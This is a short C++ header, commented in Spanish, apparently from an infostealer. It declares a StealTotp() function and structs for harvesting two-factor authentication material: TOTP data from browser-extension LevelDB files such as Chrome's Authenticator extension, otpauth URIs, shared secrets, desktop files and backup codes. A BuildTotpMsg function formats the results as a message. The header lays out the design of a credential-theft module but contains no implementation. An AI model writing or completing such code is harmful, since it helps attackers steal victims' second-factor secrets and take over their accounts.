#pragma once
#include <string>
#include <vector>
#include <cstdint>

struct TotpFile {
    std::string path;  // "TOTP/<App>_...ldb" o "TOTP/BackupCodes/<file>"
    std::vector<uint8_t> data;
};

struct TotpHit {
    std::string app;     // ej "Authenticator [chrome:Default]"
    std::string source;  // "extension-ldb", "otp-uri", "shared_secret", "desktop-file", "backup-code"
    std::string preview; // match limpio / head del fichero
    TotpFile file;       // vacio si es solo match de texto
};

struct TotpOut {
    bool found = false;
    long napps = 0;     // apps/extensiones distintas con material
    long nsecrets = 0;  // URIs otpauth + shared_secret
    long nfiles = 0;
    std::vector<TotpHit> hits;
    std::string summary;
};

TotpOut StealTotp();
std::string BuildTotpMsg(const TotpOut& t);
